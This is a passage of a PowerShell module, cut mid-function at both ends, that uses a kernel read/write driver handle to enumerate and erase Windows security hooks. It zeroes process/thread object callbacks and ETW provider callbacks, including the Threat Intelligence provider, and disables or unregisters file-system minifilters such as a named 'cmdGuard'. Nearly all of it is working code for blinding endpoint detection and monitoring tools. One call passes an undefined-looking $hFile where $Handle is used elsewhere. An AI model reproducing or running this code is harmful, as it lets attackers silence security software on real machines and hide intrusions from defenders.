        $exportName = if ($Type -eq 'ObProcess') { 'PsProcessType' } else { 'PsThreadType' }

        $exportResult = Resolve-ExportAddress -DllName "ntoskrnl.exe" -FunctionName $exportName
        if ($null -eq $exportResult) {
            Write-Error "Export $exportName not found."
            return
        }

        $ptrVA = $ntBase + $exportResult.RVA

        $objTypeVA = Read-KernelInt64Safe -Handle $Handle -VA $ptrVA
        if ($objTypeVA -eq 0) {
            Write-Error "Failed to deref $exportName."
            return
        }

        $cbListVA = 0
        $cbListOffset = 0
        foreach ($off in @(0xC8, 0xC0, 0xD0, 0xD8)) {
            $probeVA = $objTypeVA + $off
            $probeBytes = Read-KernelSafe -Handle $Handle -VA $probeVA -Size 16
            if ($null -eq $probeBytes) { continue }

            $f = Get-Int64FromBytes -Bytes $probeBytes -Offset 0
            $b = Get-Int64FromBytes -Bytes $probeBytes -Offset 8

            if ($f -eq $probeVA) {
                $cbListVA = $probeVA
                $cbListOffset = $off
                break
            }
            if (($f -gt [Int64]0xFFFF000000000000) -and ($b -gt [Int64]0xFFFF000000000000)) {
                $cbListVA = $probeVA
                $cbListOffset = $off
                break
            }
        }

        if ($cbListVA -eq 0) {
            Write-Error "Could not find CallbackList offset for $exportName."
            return
        }

        $headBytes = Read-KernelSafe -Handle $Handle -VA $cbListVA -Size 16
        $flink = Get-Int64FromBytes -Bytes $headBytes -Offset 0

        if (-not $Erase) {
            # --- ENUMERATE ---
            $results = @()
            $current = $flink
            $idx     = 0

            while ($current -ne $cbListVA -and $current -ne 0 -and $idx -lt 64) {
                $entryBytes = Read-KernelSafe -Handle $Handle -VA $current -Size 0x38
                if ($null -eq $entryBytes) { break }

                $nextFlink = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x00
                $enabled   = [BitConverter]::ToInt32($entryBytes, 0x14)
                $preOp     = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x28
                $postOp    = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x30

                $preMod  = Resolve-CallbackName -VA $preOp
                $postMod = Resolve-CallbackName -VA $postOp

                $results += [PSCustomObject]@{
                    Slot       = $idx
                    PreOp      = "0x{0:X}" -f $preOp
                    PreModule  = $preMod
                    PostOp     = "0x{0:X}" -f $postOp
                    PostModule = $postMod
                    Enabled    = $enabled
                    EntryAddr  = "0x{0:X}" -f $current
                }

                $current = $nextFlink
                $idx++
            }

            return $results
        } else {
            # --- ERASE: set Enabled field to 0 (safe disable without unlink) ---
            $current = $flink
            $idx     = 0

            while ($current -ne $cbListVA -and $current -ne 0 -and $idx -lt 64) {
                $entryBytes = Read-KernelSafe -Handle $Handle -VA $current -Size 0x38
                if ($null -eq $entryBytes) { break }

                if ($idx -eq $Slot) {
                    $enabledVA = $current + 0x14
                    $zeroBytes = [byte[]]::new(4)
                    Write-KernelVaMemory -Handle $Handle -TargetVA $enabledVA -Bytes $zeroBytes
                    Write-Host "[+] $Type callback entry $Slot disabled (Enabled=0)." -ForegroundColor Green
                    return
                }

                $current = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x00
                $idx++
            }

            Write-Warning "Slot $Slot not found (only $idx entries in list)."
        }
    }

    # ======================================================================
    # ETW PROVIDER CALLBACKS (all kernel ETW provider reg handles)
    # ======================================================================
    elseif ($Type -eq 'Etw') {
        $provHandleNames = @(
            'EtwThreatIntProvRegHandle',
            'EtwKernelProvRegHandle',
            'EtwApiCallsProvRegHandle',
            'EtwCVEAuditProvRegHandle',
            'EtwLpacProvRegHandle',
            'EtwpEventTracingProvRegHandle',
            'EtwpMemoryProvRegHandle',
            'EtwAdminlessProvRegHandle',
            'EtwSecurityMitigationsRegHandle',
            'EtwAppCompatProvRegHandle',
            'EtwpDiskProvRegHandle',
            'EtwpFileProvRegHandle',
            'EtwpNetProvRegHandle',
            'EtwpPsProvRegHandle',
            'IopLiveDumpEtwRegHandle'
        )

        # Resolve all handles and collect valid reg entries
        $providers = @()
        $globalSlot = 0

        foreach ($symName in $provHandleNames) {
            $rva = Resolve-SymbolRva -FunctionName $symName
            if ($null -eq $rva -or $rva -le 0) { continue }

            $handleVA   = $ntBase + $rva
            $regEntryVA = Invoke-VARead -Handle $Handle -VA $handleVA -BlockSize 8 -AsLong
            if ($regEntryVA -eq 0 -or $regEntryVA -gt 0) { continue }

            # Read GuidEntry +0x20
            $guidEntryVA = Invoke-VARead -Handle $Handle -VA ($regEntryVA + 0x20) -BlockSize 8 -AsLong
            $guidStr = "-"
            if ($guidEntryVA -ne 0 -and $guidEntryVA -lt 0) {
                $gLow  = Invoke-VARead -Handle $Handle -VA ($guidEntryVA + 0x28) -BlockSize 8 -AsLong
                $gHigh = Invoke-VARead -Handle $Handle -VA ($guidEntryVA + 0x30) -BlockSize 8 -AsLong
                $gBytes = [BitConverter]::GetBytes($gLow) + [BitConverter]::GetBytes($gHigh)
                $guidStr = ([Guid]::new([byte[]]$gBytes)).ToString()
            }

            # Walk RegListHead at GuidEntry +0x38
            $regListHeadVA = $guidEntryVA + 0x38
            $flink = Invoke-VARead -Handle $Handle -VA $regListHeadVA -BlockSize 8 -AsLong
            $current = $flink
            $localIdx = 0

            while ($current -ne $regListHeadVA -and $current -ne 0 -and $localIdx -lt 64) {
                $entryVA = $current

                $providers += [PSCustomObject]@{
                    GlobalSlot    = $globalSlot
                    SymbolName    = $symName
                    GUID          = $guidStr
                    EntryVA       = $entryVA
                    RegListHeadVA = $regListHeadVA
                }

                $current = Invoke-VARead -Handle $Handle -VA $entryVA -BlockSize 8 -AsLong
                $localIdx++
                $globalSlot++
            }
        }

        if ($providers.Count -eq 0) {
            Write-Warning "No ETW provider registrations found."
            return
        }

        if (-not $Erase) {
            # --- ENUMERATE ---
            $results = @()

            foreach ($prov in $providers) {
                $entryVA = $prov.EntryVA

                $callback    = Invoke-VARead -Handle $Handle -VA ($entryVA + 0x58) -BlockSize 8 -AsLong
                $cbContext   = Invoke-VARead -Handle $Handle -VA ($entryVA + 0x50) -BlockSize 8 -AsLong
                $flags       = Invoke-VARead -Handle $Handle -VA ($entryVA + 0x62) -BlockSize 8 -AsShort
                $enableMask  = Invoke-VARead -Handle $Handle -VA ($entryVA + 0x64) -BlockSize 8 -AsByte

                $modName = Resolve-CallbackName -VA $callback

                $results += [PSCustomObject]@{
                    Slot            = $prov.GlobalSlot
                    Provider        = $prov.SymbolName -replace '(Etw|ProvRegHandle|RegHandle)',''
                    GUID            = $prov.GUID
                    Callback        = "0x{0:X}"  -f $callback
                    Module          = $modName
                    CallbackContext = "0x{0:X}"  -f $cbContext
                    Flags           = "0x{0:X4}" -f $flags
                    EnableMask      = "0x{0:X8}" -f $enableMask
                    EntryAddr       = "0x{0:X}"  -f $entryVA
                }
            }

            return $results
        }
        else {
            # --- ERASE: zero the Callback pointer at +0x58 for target slot ---
            if ($Slot -lt 0 -or $Slot -ge $providers.Count) {
                Write-Error "Slot must be 0-$($providers.Count - 1)."
                return
            }

            $target  = $providers[$Slot]
            $entryVA = $target.EntryVA

            $callback = Invoke-VARead -Handle $Handle -VA ($entryVA + 0x58) -BlockSize 8 -AsLong
            if ($callback -eq 0) {
                Write-Warning "Slot $Slot ($($target.SymbolName)) Callback is already NULL."
                return
            }

            $modName = Resolve-CallbackName -VA $callback

            $callbackVA = $entryVA + 0x58
            $zeroBytes  = [byte[]]::new(8)
            Write-KernelVaMemory -Handle $Handle -TargetVA $callbackVA -Bytes $zeroBytes
            Write-Host "[+] ETW slot $Slot ($($target.SymbolName)) erased - was $modName @ 0x$("{0:X}" -f $callback)" -ForegroundColor Green
        }
    }
}
function Enum-FltMgrCallbacks {
    <#
    .SYNOPSIS
        Enumerates FltMgr minifilter callbacks by walking kernel structures.
    .DESCRIPTION
        FLTP_FRAME -> FLT_FILTER -> FLT_INSTANCE -> FLT_VOLUME -> CALLBACK_CTRL
        All offsets are PDB-verified parameters (fltMgr.sys, Win11 x64).
        Bulk-reads structs to minimize IOCTL calls.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        # -- _FLTP_FRAME --
        [int]$Off_Frame_Links         = 0x08,   # _FLTP_FRAME.Links (LIST_ENTRY)
        [int]$Off_Frame_FrameID       = 0x18,   # _FLTP_FRAME.FrameID (ULONG)
        [int]$Off_Frame_FilterList    = 0xB0,   # _FLTP_FRAME.RegisteredFilters._FLT_RESOURCE_LIST_HEAD.rList

        # -- _FLT_FILTER --  (sizeof=0x2B0)
        [int]$Off_Filter_PrimaryLink  = 0x10,   # _FLT_OBJECT.PrimaryLink (back-offset from rList entry)
        [int]$Off_Filter_Name         = 0x38,   # _FLT_FILTER.Name (UNICODE_STRING)
        [int]$Off_Filter_DriverObject = 0x60,   # _FLT_FILTER.DriverObject (ptr)
        [int]$Off_Filter_InstanceList = 0xD0,   # _FLT_FILTER.InstanceList._FLT_RESOURCE_LIST_HEAD.rList
        [int]$Off_Filter_Unload       = 0x100,  # _FLT_FILTER.FilterUnload (ptr)
        [int]$Off_Filter_Operations   = 0x1A8,  # _FLT_FILTER.Operations (ptr to FLT_OPERATION_REGISTRATION[])
        [int]$FilterBulkSize          = 0x1B0,  # Read once: covers Name..Operations

        # -- _FLT_INSTANCE --
        [int]$Off_Inst_Volume         = 0x38,   # _FLT_INSTANCE.Volume (ptr to _FLT_VOLUME)
        [int]$Off_Inst_Altitude       = 0x50,   # _FLT_INSTANCE.Altitude (UNICODE_STRING)
        [int]$Off_Inst_FilterLink     = 0x70,   # _FLT_INSTANCE.FilterLink (LIST_ENTRY)
        [int]$Off_Inst_CallbackNodes  = 0xA0,   # _FLT_INSTANCE.CallbackNodes[50] (ptr array)
        [int]$InstanceBulkSize        = 0x230,  # Read once: covers Volume..CallbackNodes[49]

        # -- _FLT_VOLUME --
        [int]$Off_Vol_DeviceName      = 0x60,   # _FLT_VOLUME.DeviceName (UNICODE_STRING)
        [int]$Off_Vol_Callbacks       = 0x120,  # _FLT_VOLUME.Callbacks (_CALLBACK_CTRL.OperationLists[50])

        # -- _CALLBACK_NODE --  (sizeof=0x30)
        [int]$Off_Node_Instance       = 0x10,   # _CALLBACK_NODE.Instance (ptr)
        [int]$Off_Node_PreOp          = 0x18,   # _CALLBACK_NODE.PreOperation (ptr)
        [int]$Off_Node_PostOp         = 0x20,   # _CALLBACK_NODE.PostOperation (ptr)
        [int]$Off_Node_Flags          = 0x28,   # _CALLBACK_NODE.Flags (ULONG)

        # -- Limits --
        [int]$MaxSlots    = 50,                 # IRP_MJ_MAXIMUM_FUNCTION + 1
        [int]$MaxNodeHops = 32,
        [int64]$OpChunkSize = 512KB,
        [int]$OpRegStride   = 0x20,             # sizeof(_FLT_OPERATION_REGISTRATION) on x64

        # -- Output switches --
        [switch]$IncludeFilterOps,
        [switch]$IncludeUnbacked,
        [switch]$IncludeSharedChain,
        [switch]$OwnedOnly,
        [switch]$RawFlags,
        [switch]$Diagnostic,
        [switch]$StepDebug
    )
    
    $FrameListHeadRva = Resolve-SymbolRva -BinaryPath C:\Windows\System32\drivers\fltMgr.sys -FunctionName FltGlobals
    if ($null -eq $FrameListHeadRva) {
        throw "Couldn't find RVA for FltGlobals"
    }

    <#
        https://github.com/alfarom256/MCP-PoC
        FltEnumerateFilters -> [FLTMGR!FltGlobals+0xc0
        _GLOBALS -> FrameList [0x58, _FLT_RESOURCE_LIST_HEAD]
        0x68, rList, _LIST_ENTRY
    #>

    $FrameListRva = $null
    try {
        $fltMgr = 'C:\Windows\System32\drivers\fltMgr.sys'
        $Frame = Resolve-StructInfo $fltMgr -TypeName '_GLOBALS'  -NoLog | ? Name -eq FrameList
        $rList = Resolve-StructInfo $fltMgr -TypeName $Frame.Type -NoLog | ? Name -eq rList
        $FrameListRva = [Int64]$Frame.Offset + [Int64]$rList.Offset
    } catch {}
    if ($FrameListRva -ne $null) {
      $FrameListHeadRva += [Int64]$FrameListRva
    } else {
      $FrameListHeadRva += [Int64]0xc0
    }

    # -- Helpers --------------------------------------------------------------
    $trace = { param([string]$M) if ($StepDebug) { Write-Warning "[Enum-FltMgrCallbacks] $M" } }
    $isKernel = { param([int64]$v) $v -lt 0 -and $v -ne 0 }
    $hex      = { param([int64]$v) '0x{0:X16}' -f $v }

    $fmtFlags = {
        param([UInt32]$r)
        if ($RawFlags) { return '0x{0:X8}' -f $r }
        if (($r -band 0xFFFF0000) -ne 0) { return '0x{0:X8}?' -f $r }
        '0x{0:X4}' -f $r
    }

    # Read UNICODE_STRING buffer from a pre-read byte[], only 1 IOCTL for the buffer itself
    $readStrFrom = {
        param([byte[]]$buf, [int]$off, [int]$Max = 8192)
        if ($buf.Length -lt ($off + 16)) { return $null }
        $len = [BitConverter]::ToUInt16($buf, $off); $maxL = [BitConverter]::ToUInt16($buf, $off + 2)
        [int64]$ptr = [BitConverter]::ToInt64($buf, $off + 8)
        if ($len -eq 0 -or ($len % 2) -ne 0 -or ($maxL -gt 0 -and $len -gt $maxL)) { return $null }
        if ($len -gt $Max -or -not (& $isKernel $ptr)) { return $null }
        $raw = Invoke-VARead -Handle $Handle -VA $ptr -BlockSize ([int]$len)
        if (-not $raw -or $raw.Count -lt $len) { return $null }
        [Text.Encoding]::Unicode.GetString($raw, 0, [int]$len).TrimEnd([char]0)
    }

    # Standalone read for volume name (not part of a bulk-read struct)
    $readStr = {
        param([int64]$VA, [int]$Max = 8192)
        if (-not (& $isKernel $VA)) { return $null }
        $h = Invoke-VARead -Handle $Handle -VA $VA -BlockSize 16
        if (-not $h -or $h.Count -lt 16) { return $null }
        & $readStrFrom $h 0 $Max
    }

    # -- Init -----------------------------------------------------------------
    & $trace "Handle: $(& $hex $Handle.ToInt64())"
    Assert-KernelHandle $Handle

    $fltMod = Get-KernelModuleInfo -Handle $Handle -ModuleName 'fltmgr.sys'
    if (-not $fltMod -or [Int64]$fltMod.ImageBase -eq 0) {
        Write-Warning "fltmgr.sys not loaded."; return @()
    }

    $baseVA = [Int64]$fltMod.ImageBase
    $headVA = $baseVA + $FrameListHeadRva
    & $trace ("FrameListHead: $(& $hex $headVA)  (Base=$(& $hex $baseVA) + 0x{0:X})" -f $FrameListHeadRva)

    # -- Bulk read frame list head (16 bytes = Flink + Blink) -------------
    $headBytes = Invoke-VARead -Handle $Handle -VA $headVA -BlockSize 16
    if (-not $headBytes -or $headBytes.Count -lt 16) {
        Write-Warning "Cannot read frame list head at $(& $hex $headVA)"; return @()
    }
    $hFlink = [BitConverter]::ToInt64($headBytes, 0)
    $hBlink = [BitConverter]::ToInt64($headBytes, 8)
    $start  = if ((& $isKernel $hFlink) -and $hFlink -ne $headVA) { $hFlink } else { $hBlink }
    & $trace "Flink=$(& $hex $hFlink) Blink=$(& $hex $hBlink) Start=$(& $hex $start)"
    if (-not (& $isKernel $start) -or $start -eq $headVA) {
        Write-Warning "Frame list empty at $(& $hex $headVA)"; return @()
    }

    # Module resolver
    $modules   = Get-KernelModuleList -Handle $Handle
    $modRanges = foreach ($m in $modules) {
        $b = [Int64]$m.ImageBase
        if ($b -lt 0 -and [Int64]$m.SizeOfImage -gt 0) {
            [PSCustomObject]@{ Base = $b; End = $b + [Int64]$m.SizeOfImage; Name = $m.Name }
        }
    }
    & $trace "Modules: $($modules.Count) loaded, $($modRanges.Count) valid ranges"
    $modCache = @{}

    $resolveMod = {
        param([Int64]$va)
        if ($modCache.ContainsKey($va)) { return $modCache[$va] }
        $hit = $null
        foreach ($r in $modRanges) { if ($va -ge $r.Base -and $va -lt $r.End) { $hit = $r.Name; break } }
        if (-not $hit) {
            $hit = Resolve-VaToModule -VA $va -Modules $modules
            if ($hit -in @($null, '', 'Unknown', '<unknown>', 'N/A')) { $hit = '<unknown>' }
        }
        $modCache[$va] = $hit
        & $trace "Resolved $(& $hex $va) -> $hit"
        $hit
    }

    # Result collection
    $results  = [Collections.Generic.List[PSCustomObject]]::new()
    $seenRows = [Collections.Generic.HashSet[string]]::new()
    $volNames = @{}
    $nodeMin  = [Math]::Max(0x30, $Off_Node_Flags + 4)

    $addRow = {
        param([string]$Scope, [uint32]$FrId, [string]$Flt, [int64]$FltVA, [int64]$DrvVA,
              [string]$InstHex, [string]$OwnerHex, [string]$Own, [string]$Alt,
              [string]$Slot, [string]$NodeHex, [string]$Fl, [int64]$CbVA, [string]$Vol)
        if ($CbVA -ge 0) { return }
        if ($OwnedOnly -and $Own -eq 'SharedFrameChain') { return }
        if (-not $IncludeSharedChain -and $Own -eq 'SharedFrameChain') { return }
        $mod = & $resolveMod $CbVA
        if (-not $IncludeUnbacked -and $mod -eq '<unknown>') { return }
        $key = "$Scope|$FrId|$FltVA|$InstHex|$OwnerHex|$Own|$Slot|$NodeHex|$CbVA"
        if (-not $seenRows.Add($key)) { return }
        $results.Add([PSCustomObject]@{
            Scope = $Scope; Frame = $FrId; Filter = $Flt; Ownership = $Own
            Alt = $Alt; Volume = $Vol; Slot = $Slot; Flags = $Fl
            Callback = & $hex $CbVA; Node = $NodeHex; Instance = $InstHex
            OwnerInst = $OwnerHex
            FilterVA  = & $hex $FltVA
            DriverVA  = if ($DrvVA -lt 0) { & $hex $DrvVA } else { '-' }
            Module = $mod
        })
    }

    # -- Walk frames ----------------------------------------------------------
    $seenFrames = [Collections.Generic.HashSet[Int64]]::new()
    $frameLink  = $start

    while ((& $isKernel $frameLink) -and $frameLink -ne $headVA -and $seenFrames.Add($frameLink)) {
        $frameBase = $frameLink - $Off_Frame_Links

        # -- Bulk read frame header: FrameID (0x18) + FilterList Flink (0xB0) --
        $frSize  = $Off_Frame_FilterList + 8   # read up to rList Flink
        $frBytes = Read-KernelSafe -Handle $Handle -VA $frameBase -Size $frSize
        if (-not $frBytes -or $frBytes.Length -lt $frSize) {
            & $trace "Frame read failed at $(& $hex $frameBase)"; break
        }
        $frId      = [BitConverter]::ToUInt32($frBytes, $Off_Frame_FrameID)
        $fltLink   = [BitConverter]::ToInt64($frBytes, $Off_Frame_FilterList)
        $fltHeadVA = $frameBase + $Off_Frame_FilterList
        & $trace "Frame: base=$(& $hex $frameBase) id=$frId"

        $seenFlt = [Collections.Generic.HashSet[Int64]]::new()
        $fltN    = 0

        while ((& $isKernel $fltLink) -and $fltLink -ne $fltHeadVA -and $seenFlt.Add($fltLink)) {
            $fltN++
            $fltVA = $fltLink - $Off_Filter_PrimaryLink

            # -- Bulk read filter: 0x1B0 bytes covers Name..Operations ----
            $fb = Read-KernelSafe -Handle $Handle -VA $fltVA -Size $FilterBulkSize
            $fbLen = if ($fb) { $fb.Length } else { 0 }
            if ($fbLen -lt ($Off_Filter_Name + 16)) {
                & $trace "Filter bulk read too short ($fbLen) at $(& $hex $fltVA)"; break
            }

            # Extract fields from bulk buffer (with length guards)
            $name   = & $readStrFrom $fb $Off_Filter_Name          # 1 IOCTL for name buffer
            if (-not $name) { $name = & $hex $fltVA }
            $drvObj = if ($fbLen -ge ($Off_Filter_DriverObject + 8)) { [BitConverter]::ToInt64($fb, $Off_Filter_DriverObject) } else { 0 }
            & $trace "Filter #${fltN}: $name va=$(& $hex $fltVA)"

            # -- Filter-level operations (optional, from bulk buffer if long enough) -
            if ($IncludeFilterOps) {
                $unload = if ($fbLen -ge ($Off_Filter_Unload + 8)) { [BitConverter]::ToInt64($fb, $Off_Filter_Unload) } else { 0 }
                if ($unload -lt 0) {
                    & $addRow 'Filter' $frId $name $fltVA $drvObj '-' '-' 'FilterStatic' '-' 'Unload' '-' '-' $unload '-'
                }
                $opVA = if ($fbLen -ge ($Off_Filter_Operations + 8)) { [BitConverter]::ToInt64($fb, $Off_Filter_Operations) } else { 0 }
                if ($opVA -lt 0) {
                    $need = 64 * $OpRegStride
                    $opBlk = try { Invoke-VARead -Handle $Handle -VA $opVA -BlockSize ([Math]::Max($need, $OpChunkSize)) } catch { $null }
                    $ok = $opBlk -is [byte[]] -and $opBlk.Length -ge $need
                    for ($i = 0; $i -lt 64; $i++) {
                        $o = $i * $OpRegStride
                        if ($ok) {
                            $maj = $opBlk[$o]; $fl = & $fmtFlags ([BitConverter]::ToUInt32($opBlk, $o+4))
                            $pre = [BitConverter]::ToInt64($opBlk, $o+8); $pst = [BitConverter]::ToInt64($opBlk, $o+16)
                        } else {
                            $ob = Read-KernelSafe -Handle $Handle -VA ($opVA + $o) -Size 24
                            if (-not $ob -or $ob.Length -lt 24) { break }
                            $maj = $ob[0]; $fl = & $fmtFlags ([BitConverter]::ToUInt32($ob, 4))
                            $pre = [BitConverter]::ToInt64($ob, 8); $pst = [BitConverter]::ToInt64($ob, 16)
                        }
                        $s = '0x{0:X2}' -f $maj
                        if ($pre -lt 0) { & $addRow 'Op-Pre'  $frId $name $fltVA $drvObj '-' '-' 'FilterStatic' '-' $s '-' $fl $pre '-' }
                        if ($pst -lt 0) { & $addRow 'Op-Post' $frId $name $fltVA $drvObj '-' '-' 'FilterStatic' '-' $s '-' $fl $pst '-' }
                        if ($maj -eq 0x80) { & $trace "Filter $name OpArray[$i]: sentinel"; break }
                    }
                }
            }

            # -- Walk instances (InstanceList Flink from bulk buffer if available) -
            $iHeadVA = $fltVA + $Off_Filter_InstanceList
            $iLink   = if ($fbLen -ge ($Off_Filter_InstanceList + 8)) {
                           [BitConverter]::ToInt64($fb, $Off_Filter_InstanceList)
                       } else {
                           Read-KernelInt64Safe -Handle $Handle -VA $iHeadVA
                       }
            $seenI   = [Collections.Generic.HashSet[Int64]]::new()
            $iN      = 0

            while ((& $isKernel $iLink) -and $iLink -ne $iHeadVA -and $seenI.Add($iLink)) {
                $iN++
                $iVA = $iLink - $Off_Inst_FilterLink

                # -- Bulk read instance: 0x228 bytes covers Volume..CallbackNodes[49] --
                $ib = Read-KernelSafe -Handle $Handle -VA $iVA -Size $InstanceBulkSize
                $ibLen = if ($ib) { $ib.Length } else { 0 }
                if ($ibLen -lt ($Off_Inst_FilterLink + 8)) {
                    & $trace "Instance bulk read too short ($ibLen) at $(& $hex $iVA)"; break
                }
                if ($ibLen -lt ($Off_Inst_CallbackNodes + $MaxSlots * 8)) {
                    & $trace "Instance partial read ($ibLen/$InstanceBulkSize) at $(& $hex $iVA)"
                }

                # Extract from bulk buffer - zero extra IOCTLs for these
                $vVA = if ($ibLen -ge ($Off_Inst_Volume + 8))    { [BitConverter]::ToInt64($ib, $Off_Inst_Volume) } else { 0 }
                $alt = if ($ibLen -ge ($Off_Inst_Altitude + 16)) { & $readStrFrom $ib $Off_Inst_Altitude } else { $null }
                & $trace "Filter $name Inst #${iN}: $(& $hex $iVA) alt='$alt'"

                if (-not (& $isKernel $vVA)) {
                    & $trace "Inst $(& $hex $iVA): bad Volume $(& $hex $vVA), skip"
                    $iLink = [BitConverter]::ToInt64($ib, $Off_Inst_FilterLink); continue
                }

                # Volume device name (cached, only 2 IOCTLs on first hit)
                if (-not $volNames.ContainsKey($vVA)) {
                    $vn = & $readStr ($vVA + $Off_Vol_DeviceName)
                    $volNames[$vVA] = if ($vn) { $vn } else { & $hex $vVA }
                    & $trace "Volume $(& $hex $vVA) = $($volNames[$vVA])"
                }
                $vol = $volNames[$vVA]

                # CallbackNodes[0..49] already in bulk buffer at Off_Inst_CallbackNodes
                for ($s = 0; $s -lt $MaxSlots; $s++) {
                    $cnOff = $Off_Inst_CallbackNodes + $s * 8
                    if (($cnOff + 8) -gt $ibLen) { break }
                    $nVA = [BitConverter]::ToInt64($ib, $cnOff)
                    if (-not (& $isKernel $nVA)) { continue }

                    $sHead = $vVA + $Off_Vol_Callbacks + (0x10 * $s)
                    $seenN = [Collections.Generic.HashSet[Int64]]::new()
                    $cur   = $nVA
                    $hop   = 0
                    & $trace "Inst $(& $hex $iVA) Slot $($s): node=$(& $hex $nVA) head=$(& $hex $sHead)"

                    while ((& $isKernel $cur) -and $cur -ne $sHead -and $hop -lt $MaxNodeHops -and $seenN.Add($cur)) {
                        $hop++
                        $nb = Read-KernelSafe -Handle $Handle -VA $cur -Size $nodeMin
                        if (-not $nb -or $nb.Length -lt $nodeMin) { break }

                        $nxt   = [BitConverter]::ToInt64($nb, 0x00)
                        $own   = [BitConverter]::ToInt64($nb, $Off_Node_Instance)
                        $preOp = [BitConverter]::ToInt64($nb, $Off_Node_PreOp)
                        $pstOp = [BitConverter]::ToInt64($nb, $Off_Node_PostOp)
                        $fl    = & $fmtFlags ([BitConverter]::ToUInt32($nb, $Off_Node_Flags))

                        $nH = & $hex $cur; $iH = & $hex $iVA
                        $oH = if ($own -lt 0) { & $hex $own } else { '-' }
                        $ow = if ($own -eq $iVA) { 'Owned' }
                             elseif ($own -lt 0)  { 'SharedFrameChain' }
                             else                  { 'InvalidOwner' }

                        & $trace "Slot $s hop ${hop}: node=$nH own=$oH ($ow) pre=$(& $hex $preOp) post=$(& $hex $pstOp) fl=$fl"

                        if ($ow -ne 'InvalidOwner') {
                            if ($preOp -lt 0 -and $pstOp -lt 0 -and $preOp -eq $pstOp) {
                                & $addRow 'Node-PrePost' $frId $name $fltVA $drvObj $iH $oH $ow $alt ([string]$s) $nH $fl $preOp $vol
                            } else {
                                if ($preOp -lt 0)  { & $addRow 'Node-Pre'  $frId $name $fltVA $drvObj $iH $oH $ow $alt ([string]$s) $nH $fl $preOp $vol }
                                if ($pstOp -lt 0) { & $addRow 'Node-Post' $frId $name $fltVA $drvObj $iH $oH $ow $alt ([string]$s) $nH $fl $pstOp $vol }
                            }
                        }

                        if (-not (& $isKernel $nxt) -or $nxt -eq $cur -or $nxt -eq $sHead) {
                            & $trace "Slot $s hop ${hop}: stop nxt=$(& $hex $nxt)"; break
                        }
                        $cur = $nxt
                    }
                }

                # Next instance link - from bulk buffer (already length-checked above)
                $iLink = [BitConverter]::ToInt64($ib, $Off_Inst_FilterLink)
                if (-not (& $isKernel $iLink)) { break }
            }

            # Next filter link - need to read from list entry (not in filter bulk)
            $fltLink = Read-KernelInt64Safe -Handle $Handle -VA $fltLink
        }

        & $trace "End frame $($frId): Filters=$fltN"
        $frameLink = Read-KernelInt64Safe -Handle $Handle -VA $frameLink
    }

    & $trace "Done. Total rows: $($results.Count)"
    $results
}
function Remove-FltCallback {
    <#
    .SYNOPSIS
        Disables or fully unregisters a minifilter by name.
    .DESCRIPTION
        Enumerates FltMgr callbacks via Enum-FltMgrCallbacks, finds the target
        filter, and kills it using one of two methods:
          MarkDeleting  - FltpMarkAllCallbacksForDeletion per instance (soft, safe)
          Unregister    - FltUnregisterFilter on the filter itself (nuclear)
    .EXAMPLE
        $h = Get-DriverHandle KernelHelper -LoadService
        Remove-FltCallback -Handle $h -FilterName 'cmdGuard' -Method MarkDeleting
        Remove-FltCallback -Handle $h -FilterName 'cmdGuard' -Method Unregister
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,
        [Parameter(Mandatory)]
        [string]$FilterName,
        [ValidateSet('MarkDeleting','Unregister', 'All')]
        [string]$Method = 'MarkDeleting'
    )

    # -- 1. Enumerate all callbacks ------------------------------------------
    Write-Host "[*] Enumerating FltMgr callbacks..." -ForegroundColor Cyan
    $all = Enum-FltMgrCallbacks -Handle $Handle -IncludeFilterOps
    if (-not $all -or $all.Count -eq 0) {
        Write-Warning "Enum-FltMgrCallbacks returned nothing."; return
    }

    # -- 2. Find target filter -----------------------------------------------
    $hits = $all | Where-Object { $_.Filter -ieq $FilterName }
    if (-not $hits -or @($hits).Count -eq 0) {
        Write-Warning "Filter '$FilterName' not found in enumeration."
        Write-Host "[i] Available filters:" -ForegroundColor Yellow
        $all | Select-Object -ExpandProperty Filter -Unique | Sort-Object | ForEach-Object { Write-Host "      $_" }
        return
    }

    $hexStr  = ($hits[0].FilterVA) -replace '^0x', ''
    $filterVA = [Convert]::ToInt64($hexStr, 16)

    # Parse hex string back to Int64
    $filterVA  = [Convert]::ToInt64($hits[0].FilterVA, 16)

    $instances = @($hits | Where-Object { $_.Scope -like 'Node-*' } |
                   Select-Object -ExpandProperty Instance -Unique |
                   Where-Object { $_ -and $_ -ne '-' })

    $volumes   = @($hits | Where-Object { $_.Volume -and $_.Volume -ne '-' } |
                   Select-Object -ExpandProperty Volume -Unique)

    Write-Host "[*] Target: $FilterName" -ForegroundColor Green
    Write-Host "    FilterVA:  $($hits[0].FilterVA)"
    Write-Host "    Instances: $($instances.Count)  ($($volumes -join ', '))"
    Write-Host "    Callbacks: $(@($hits).Count) total rows"
    Write-Host "    Method:    $Method" -ForegroundColor Yellow

    # -- 3. Resolve fltMgr base ----------------------------------------------
    $fltBase = [Int64](Get-KernelModuleInfo -Handle $Handle -ModuleName 'fltmgr.sys').ImageBase
    if ($fltBase -ge 0) {
        Write-Warning "Cannot resolve fltMgr.sys base address."; return
    }

    # -- 4. Execute ----------------------------------------------------------
    if ($Method -match 'MarkDeleting|All') {
        # FltpMarkAllCallbacksForDeletion - internal, takes PFLT_INSTANCE
        if ($instances.Count -eq 0) {
            Write-Warning "No instances found for '$FilterName' - nothing to mark."
            return
        }

        $rva = Resolve-SymbolRva -BinaryPath "C:\Windows\System32\drivers\fltMgr.sys" `
                                 -FunctionName "FltpMarkAllCallbacksForDeletion"
        $funcVA = $fltBase + $rva
        Write-Host "[*] FltpMarkAllCallbacksForDeletion at 0x$($funcVA.ToString('X16'))" -ForegroundColor Cyan

        foreach ($inst in $instances) {
            $hexStr  = $inst -replace '^0x', ''
            $instInt = [Convert]::ToInt64($hexStr, 16)
            Write-Host "[!] Marking instance $inst ..." -ForegroundColor Yellow
            Invoke-KernelFunctionAtVa -Handle $hFile -FunctionVA $funcVA -Args @([IntPtr]$instInt)
            Write-Host "[+] Done - INSFL_DELETING set on $inst" -ForegroundColor Green
        }
        Write-Host "[+] All $($instances.Count) instance(s) of '$FilterName' marked for deletion." -ForegroundColor Green
    }
    if ($Method -match 'Unregister|All') {
        # FltUnregisterFilter - exported, takes PFLT_FILTER
